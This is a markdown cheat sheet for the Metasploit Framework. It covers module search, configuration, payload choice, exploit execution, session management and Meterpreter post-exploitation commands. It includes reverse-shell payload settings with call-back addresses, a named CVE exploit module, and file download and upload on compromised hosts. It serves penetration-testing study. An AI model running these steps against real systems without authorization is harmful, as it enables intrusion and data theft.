# 💥 Metasploit Framework

Metasploit Framework is an open-source penetration testing framework used to discover, validate and exploit security vulnerabilities in authorized environments.

It provides modules for vulnerability exploitation, auxiliary operations, payload generation, post-exploitation and security testing.

## 🧩 Module Types

| Module | Description |
|---|---|
| `exploit` | Exploits a vulnerability to execute an action on a target |
| `auxiliary` | Performs scanning, enumeration and other operations |
| `payload` | Defines the code executed after successful exploitation |
| `encoder` | Encodes payloads |
| `evasion` | Provides evasion techniques |
| `post` | Performs post-exploitation operations |
| `nop` | Provides No Operation instructions |

## 🚀 Starting Metasploit

```bash
msfconsole
```

Start without the startup banner:

```bash
msfconsole -q
```

Display help:

```bash
help
```

## 🔍 Searching for Modules

### 1. Search by vulnerability or technology

```bash
search apache
search wordpress
search smb
search type:exploit
search type:auxiliary
```

### 2. Search by CVE

```bash
search cve:2023-25194
```

### 3. Search by platform

```bash
search platform:linux
search platform:windows
```

### 4. Search by module type and keyword

```bash
search type:exploit name:apache
```

### 5. Display module information

```bash
info MODULE
```

Example:

```bash
info exploit/multi/http/apache_druid_cve_2023_25194
```

## ⚙️ Selecting and Configuring Modules

### 1. Select a module

```bash
use MODULE
```

Example:

```bash
use exploit/multi/http/apache_druid_cve_2023_25194
```

### 2. Display module options

```bash
show options
```

### 3. Display advanced options

```bash
show advanced
```

### 4. Display available payloads

```bash
show payloads
```

### 5. Set an option

```bash
set OPTION VALUE
```

Example:

```bash
set RHOSTS 10.10.10.10
set RPORT 80
```

### 6. Set an option globally

```bash
setg OPTION VALUE
```

Global options remain available across modules in the current console session.

### 7. Unset an option

```bash
unset OPTION
```

### 8. Reset module options

```bash
unset all
```

### 9. Return to the main console

```bash
back
```

## 🎯 Target Configuration

| Option | Description |
|---|---|
| `RHOSTS` | Remote target IP address or range |
| `RHOST` | Remote target IP address |
| `RPORT` | Remote target port |
| `LHOST` | Local IP address for a reverse connection |
| `LPORT` | Local listening port |
| `TARGET` | Target configuration or platform |
| `PAYLOAD` | Payload to use |
| `THREADS` | Number of concurrent threads, when supported |

**Important:** Not every module uses every option. Always check `show options` and `info`.

## 💻 Payloads

A payload defines what happens after an exploit succeeds.

### Common Payload Types

| Type | Description |
|---|---|
| Singles | Self-contained payloads |
| Stagers | Small components that establish a connection |
| Stages | Larger components transferred after a stager |
| Meterpreter | Advanced payload providing an interactive session |
| Shell | Provides a command-line shell |

### Common Payload Examples

```text
generic/shell_reverse_tcp
windows/x64/meterpreter/reverse_tcp
linux/x64/meterpreter/reverse_tcp
```

### Select a payload

```bash
set PAYLOAD windows/x64/meterpreter/reverse_tcp
```

### Configure a reverse payload

```bash
set LHOST 10.10.14.5
set LPORT 4444
```

The `LHOST` must be reachable from the target in the intended lab network.

## ▶️ Running Modules

### 1. Run the selected module

```bash
run
```

### 2. Execute an exploit

```bash
exploit
```

### 3. Run in the background

```bash
exploit -j
```

### 4. Check running jobs

```bash
jobs
```

### 5. Display job information

```bash
jobs -l
```

### 6. Stop a job

```bash
jobs -k JOB_ID
```

## 🔌 Managing Sessions

### 1. List active sessions

```bash
sessions
```

### 2. List sessions with details

```bash
sessions -l
```

### 3. Interact with a session

```bash
sessions -i SESSION_ID
```

### 4. Run a session in the background

```bash
background
```

Alternatively, use `Ctrl + Z` when supported by the session.

### 5. Terminate a session

```bash
sessions -k SESSION_ID
```

### 6. Terminate all sessions

```bash
sessions -K
```

## 🖥️ Meterpreter

Meterpreter is an advanced payload that provides an interactive interface for post-exploitation activities.

### System Information

```bash
sysinfo
getuid
getpid
```

| Command | Description |
|---|---|
| `sysinfo` | Displays system information |
| `getuid` | Displays the current user |
| `getpid` | Displays the current process ID |
| `ps` | Lists running processes |
| `pwd` | Displays the current directory |
| `getwd` | Displays the current working directory |

### File System Navigation

```bash
pwd
ls
cd DIRECTORY
cat FILE
```

### File Operations

```bash
download REMOTE_FILE LOCAL_PATH
upload LOCAL_FILE REMOTE_PATH
```

### Network Information

```bash
ipconfig
route
netstat
arp
```

### Session Management

```bash
background
sessions
exit
```

`exit` closes the current Meterpreter session.

## 🧰 Auxiliary Modules

Auxiliary modules perform tasks such as scanning, enumeration and service interaction without necessarily exploiting a vulnerability.

### Search for auxiliary modules

```bash
search type:auxiliary smb
search type:auxiliary scanner
```

### Example: SMB Version Detection

```bash
use auxiliary/scanner/smb/smb_version
show options
set RHOSTS 10.10.10.10
run
```

### Example: Port Scanning

```bash
use auxiliary/scanner/portscan/tcp
show options
set RHOSTS 10.10.10.10
set PORTS 1-1000
run
```

Only run scans against systems within your authorized scope.

## 📦 Useful Console Commands

| Command | Description |
|---|---|
| `help` | Displays available commands |
| `search` | Searches modules |
| `use` | Selects a module |
| `info` | Displays module information |
| `show options` | Displays module configuration |
| `show payloads` | Lists compatible payloads |
| `show targets` | Lists supported targets |
| `set` | Sets an option |
| `setg` | Sets a global option |
| `unset` | Removes an option |
| `run` | Executes a module |
| `exploit` | Runs an exploit module |
| `sessions` | Manages sessions |
| `jobs` | Manages background jobs |
| `back` | Leaves the current module |
| `spool` | Logs console output to a file |
| `version` | Displays framework version |
| `exit` | Exits Metasploit |

## 🔄 Typical Metasploit Workflow

```text
1. Search for a module
        |
        v
2. Inspect module information
        |
        v
3. Select the module
        |
        v
4. Configure required options
        |
        v
5. Select a compatible payload
        |
        v
6. Verify configuration
        |
        v
7. Execute the module
        |
        v
8. Manage the resulting session
        |
        v
9. Perform authorized post-exploitation
```

## ⚠️ Important Notes

- Always inspect a module with `info` before using it.
- Verify required options with `show options`.
- A compatible payload does not guarantee successful exploitation.
- `RHOSTS` identifies the remote target, while `LHOST` identifies the local callback address.
- A reverse payload requires network connectivity from the target to the listener.
- A successful exploit does not necessarily provide elevated privileges.
- Modules can behave differently depending on target versions and configurations.
- Use Metasploit only in authorized labs or penetration tests.

## ⚡ Quick Reference

```bash
# Search
search apache
search cve:2023-25194
search type:exploit
search type:auxiliary smb

# Module configuration
use MODULE
info
show options
show advanced
show payloads
set RHOSTS TARGET_IP
set RPORT TARGET_PORT
set PAYLOAD PAYLOAD_NAME
set LHOST LOCAL_IP
set LPORT 4444
unset OPTION

# Execution
run
exploit
exploit -j

# Jobs
jobs
jobs -l
jobs -k JOB_ID

# Sessions
sessions -l
sessions -i SESSION_ID
sessions -k SESSION_ID

# Meterpreter
sysinfo
getuid
getpid
ps
ipconfig
netstat
pwd
ls
download FILE
upload FILE

# Console
back
help
version
exit
```

## 🔗 Resources

- [Metasploit Framework](https://github.com/rapid7/metasploit-framework)
- [Official Documentation](https://docs.metasploit.com/)
- [Metasploit Unleashed](https://www.offsec.com/metasploit-unleashed/)
- [Rapid7 Module Database](https://www.rapid7.com/db/)
